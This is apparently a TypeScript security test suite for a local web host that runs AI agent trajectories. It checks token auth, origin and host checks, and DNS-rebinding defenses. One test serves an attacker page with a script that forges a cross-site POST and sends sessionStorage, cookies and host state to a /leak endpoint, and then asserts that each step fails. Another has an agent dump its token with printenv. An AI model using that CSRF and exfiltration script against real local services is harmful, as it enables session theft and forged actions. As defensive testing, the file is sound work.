import assert from "node:assert/strict";
import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import { createServer, request as httpRequest, Server } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { test } from "node:test";
import {
  call,
  humanToken,
  launchBrowser,
  rows,
  say,
  scriptedProvider,
  send,
  serve,
  settled,
  startHost,
  tempDir,
} from "./harness.ts";

function filesContaining(dir: string, needle: string) {
  return readdirSync(dir, { recursive: true, encoding: "utf8" })
    .map((name) => join(dir, name))
    .filter((path) => statSync(path).isFile() && readFileSync(path).includes(needle));
}

// A request with exactly these headers, Host included, as a rebound DNS name or another page would send it.
function raw(url: string, path: string, headers: Record<string, string>, body?: unknown) {
  return new Promise<number>((resolve, reject) => {
    const req = httpRequest(url + path, { method: body === undefined ? "GET" : "POST", headers }, (response) => {
      response.destroy();
      resolve(response.statusCode!);
    });
    req.on("error", reject);
    req.end(body === undefined ? undefined : JSON.stringify(body));
  });
}

type StatusRequest = (path: string, headers: Record<string, string>, body?: unknown) => Promise<number>;

// Apply the same access-control matrix to every public page, protected read and mutation.
async function assertUntrustedRequests(
  status: StatusRequest,
  url: string,
  launch: () => string,
  code: string,
  humanHeaders: Record<string, string>,
  pages: string[],
  reads: string[],
  humanOnly: [string, unknown][],
  ops: [string, unknown][],
) {
  for (const path of pages)
    assert.equal(await status(path, {}), 200, `${path} holds no workspace data and needs no identity`);
  const strangers: Record<string, string>[] = [
    {},
    { authorization: "Bearer not-a-token" },
    { authorization: `Bearer ${code}` },
  ];
  for (const headers of strangers) {
    for (const path of reads) assert.equal(await status(path, headers), 401, `${path} without identity`);
    for (const [path, body] of [...humanOnly, ...ops])
      assert.equal(await status(path, headers, body), 401, `${path} without identity`);
  }
  // Another site, another local port, or a rebound DNS name gets nothing, even holding the human's token.
  const foreign: Record<string, string>[] = [
    { origin: "http://127.0.0.1:1" },
    { origin: "null" },
    { origin: "https://example.com" },
    { host: `rebound.example:${new URL(url).port}` },
    { host: `localhost:${new URL(url).port}` },
  ];
  for (const headers of foreign) {
    for (const path of [...pages, ...reads])
      assert.equal(await status(path, { ...humanHeaders, ...headers }), 403, `${path} with ${JSON.stringify(headers)}`);
    for (const [path, body] of [
      ...humanOnly,
      ...ops,
      ["api/session", { code: launch().split("code=")[1] }] as [string, unknown],
    ])
      assert.equal(
        await status(path, { ...humanHeaders, ...headers }, body),
        403,
        `${path} with ${JSON.stringify(headers)}`,
      );
  }
}

test("only the human's token does human actions; a trajectory token reads and calls operations; no identity, a foreign origin or a foreign host is refused", async () => {
  const stateDir = tempDir("apple-pi-state-");
  const work = tempDir("apple-pi-work-");
  const checkpointDir = join(tempDir("apple-pi-checkpoint-"), "cp");
  const { faux } = scriptedProvider({
    Mira: [call("bash", { command: `printenv APPLE_PI_TOKEN > ${work}/token` }), say("ok")],
  });
  let host = await startHost(stateDir, work, faux);
  let stopRequested = false;
  let server = await serve(host, 0, () => (stopRequested = true));
  const status = (path: string, headers: Record<string, string>, body?: unknown) =>
    raw(server.url, path, { host: new URL(server.url).host, ...headers }, body);
  const secrets: string[] = [];
  try {
    await send(host, "Mira", "Note your token.");
    await settled(host);
    const token = readFileSync(join(work, "token"), "utf8").trim();
    const human = await humanToken(server);
    const code = new URLSearchParams(new URL(server.launch()).hash.slice(1)).get("code")!;
    assert.equal(await status("api/session", {}, { code }), 200);
    assert.equal(await status("api/session", {}, { code }), 401, "a used launch code is dead");
    secrets.push(token, human, code);

    const bearer = { authorization: `Bearer ${token}` };
    const humanHeaders = { authorization: `Bearer ${human}` };
    const pages = ["", "app.js", "app.css", "t/Mira"];
    const reads = [
      "api/state",
      "api/models",
      "api/events",
      "api/trajectories/Mira/entries",
      "api/trajectories/Mira/inferences",
      "api/trajectories/Mira/script-calls",
      "api/inferences/1/stack",
      "api/tasks/1/messages",
      "api/tasks/1/instruments",
      `api/file?path=${encodeURIComponent(join(work, "token"))}`,
      "api/mentions?text=task",
      "api/entries/none",
      "api/terminals/none/stream?view=v",
    ];
    const humanOnly: [string, unknown][] = [
      ["api/stop", {}],
      ["api/desktop-preferences", { "apple-pi-theme": "dark" }],
      ["api/trajectories/Mira/model", { model: "", effort: "" }],
      ["api/bash/budget", { total: 500 }],
      ["api/commands/999/cancel", {}],
      ["api/checkpoint", { dir: checkpointDir }],
      ["api/terminals", { view: "v" }],
      ["api/terminals/none/take", { view: "v" }],
      ["api/terminals/none/release", { view: "v" }],
      ["api/terminals/none/hangup", { view: "v" }],
      ["api/choices", { path: join(work, "token"), revision: "x", option: "a" }],
      ["api/host/stop", {}],
    ];
    const ops: [string, unknown][] = [["api/tools/introspect", { query: "SELECT 1" }]];

    await assertUntrustedRequests(
      status,
      server.url,
      () => server.launch(),
      code,
      humanHeaders,
      pages,
      reads,
      humanOnly,
      ops,
    );

    for (const [path, body] of humanOnly)
      assert.equal(await status(path, bearer, body), 403, `${path} with a trajectory token`);
    assert.deepEqual([host.state().terminals.length, stopRequested], [0, false]);
    assert.equal(await status("api/tools/task_create", bearer, { title: "Mira's task" }), 200);
    for (const path of reads)
      assert.ok(![401, 403].includes(await status(path, bearer)), `${path} with a trajectory token`);

    const sameOrigin = { ...humanHeaders, origin: server.url.slice(0, -1) };
    assert.equal(await status("api/tools/task_create", sameOrigin, { title: "Human task" }), 200);
    for (const [path, body] of humanOnly)
      assert.ok(![401, 403].includes(await status(path, sameOrigin, body)), `${path} as the human`);
    for (const path of reads) assert.ok(![401, 403].includes(await status(path, humanHeaders)), `${path} as the human`);
    await settled(host);
    assert.equal(stopRequested, true);
    assert.deepEqual(
      rows(
        stateDir,
        "SELECT t.title, c.name FROM tasks t LEFT JOIN trajectories c ON c.id = t.created_by ORDER BY t.id",
      ),
      [
        ["Mira's task", "Mira"],
        ["Human task", null],
      ],
    );
    assert.ok(existsSync(join(checkpointDir, "workspace.db")));
  } finally {
    await host.stop();
    await server.close();
  }

  // Identities live in one host's memory: after a restart the old tokens are refused.
  host = await startHost(stateDir, work, faux);
  server = await serve(host, 0, () => {});
  try {
    for (const old of secrets.slice(0, 2))
      assert.equal(
        await status("api/state", { authorization: `Bearer ${old}` }),
        401,
        "a token from an earlier host start",
      );
  } finally {
    await host.stop();
    await server.close();
  }
  for (const secret of secrets) {
    assert.deepEqual(
      filesContaining(stateDir, secret),
      [],
      "no identity secret is in the state directory or its SQLite file",
    );
    assert.deepEqual(filesContaining(checkpointDir, secret), [], "no identity secret is in the checkpoint");
  }
});

test("a page on another local port finds no credential to replay and cannot act as the human; the token never travels in a URL", async () => {
  const stateDir = tempDir("apple-pi-state-");
  const { faux } = scriptedProvider({ Mira: [] });
  const host = await startHost(stateDir, tempDir("apple-pi-work-"), faux);
  const server = await serve(host, 0, () => {});
  const hostOrigin = server.url.slice(0, -1);

  // Every request line and header set the host's server receives.
  const seen: string[] = [];
  // Preserve the original method for restoration; the wrapper invokes it with the server receiver.
  // oxlint-disable-next-line typescript/unbound-method
  const emit = Server.prototype.emit;
  Server.prototype.emit = function (this: Server, event: string, ...args: any[]) {
    if (event === "request") seen.push(`${args[0].method} ${args[0].url} ${JSON.stringify(args[0].headers)}`);
    return emit.call(this, event, ...args) as boolean;
  } as typeof emit;
  const logs: string[] = [];
  // Preserve the original method for restoration; the wrapper invokes it with stdout as receiver.
  // oxlint-disable-next-line typescript/unbound-method
  const write = process.stdout.write;
  process.stdout.write = ((chunk: string, ...rest: any[]) => (
    logs.push(String(chunk)),
    write.call(process.stdout, chunk, ...rest)
  )) as typeof process.stdout.write;

  // The reviewer's attack: a page on another 127.0.0.1 port tries to act on the host, and its own server
  // looks for anything it could replay.
  const received: Record<string, string | undefined>[] = [];
  const attacker = createServer((req, res) => {
    received.push({ url: req.url, cookie: req.headers.cookie, authorization: req.headers.authorization });
    res.writeHead(200, { "content-type": "text/html" });
    res.end(`<script>
      const send = (body) => fetch("${hostOrigin}/api/tools/send", { method: "POST", mode: "no-cors", credentials: "include", headers: { "content-type": "text/plain" }, body });
      send(JSON.stringify({ to: ["Mira"], message: "CSRF from another port" }));
      fetch("${hostOrigin}/api/state", { credentials: "include" }).then((r) => r.text()).then((t) => fetch("/leak?" + encodeURIComponent(t))).catch(() => fetch("/leak?blocked"));
      fetch("/leak?" + encodeURIComponent(JSON.stringify(sessionStorage) + document.cookie));
    </script>`);
  });
  await new Promise<void>((resolve) => attacker.listen(0, "127.0.0.1", () => resolve()));
  const attackerUrl = `http://127.0.0.1:${(attacker.address() as AddressInfo).port}/`;
  const browser = await launchBrowser();
  try {
    const context = await browser.newContext();
    const page = await context.newPage();
    const launch = server.launch();
    await page.goto(launch);
    await page.locator(".hostbar .brand").waitFor();
    assert.ok(!page.url().includes("code="), "the page removes the launch code from its address");
    const token = await page.evaluate(() => sessionStorage.getItem("apple-pi-token"));
    assert.ok(token && token.length >= 32);
    await page.reload();
    await page.locator(".hostbar .brand").waitFor();

    await page.goto(attackerUrl);
    await page.waitForFunction(
      () => performance.getEntriesByType("resource").filter((e) => e.name.includes("/leak?")).length >= 2,
    );
    await page.waitForTimeout(500);
    const leaks = received.map((r) => JSON.stringify(r)).join("\n");
    assert.ok(!leaks.includes(token), `the other port's server saw no credential: ${leaks}`);
    assert.ok(received.every((r) => r.cookie === undefined && r.authorization === undefined));
    assert.ok(
      received.some((r) => r.url === "/leak?blocked"),
      `the other port's page could not read host state: ${leaks}`,
    );
    assert.deepEqual(
      rows(stateDir, "SELECT body FROM messages WHERE body LIKE 'CSRF%'"),
      [],
      "the other port's page could not send as the human",
    );

    // A fresh tab, or the launch URL again, has no identity and says how to get one.
    for (const url of [server.url, launch]) {
      const stranger = await context.newPage();
      await stranger.goto(url);
      await stranger.getByText("Press Enter in the host's terminal.").waitFor();
      await stranger.close();
    }

    const requestLines = seen.map((line) => line.slice(0, line.indexOf(" {")));
    assert.ok(requestLines.length > 10);
    for (const secret of [token, new URLSearchParams(new URL(launch).hash.slice(1)).get("code")!])
      assert.deepEqual(
        requestLines.filter((line) => line.includes(secret)),
        [],
        "no request line the server received carries the token or code",
      );
    assert.ok(
      seen.every((line) => !line.includes('"cookie"')),
      "no request carries a cookie",
    );
    assert.ok(
      seen.some((line) => line.includes(`"authorization":"Bearer ${token}"`)),
      "the page sends its token in the header",
    );
    assert.ok(!logs.join("").includes(token), "no log carries the token");
    assert.deepEqual(filesContaining(stateDir, token), [], "the state directory holds no token");
  } finally {
    Server.prototype.emit = emit;
    process.stdout.write = write;
    await browser.close();
    attacker.close();
    await host.stop();
    await server.close();
  }
});
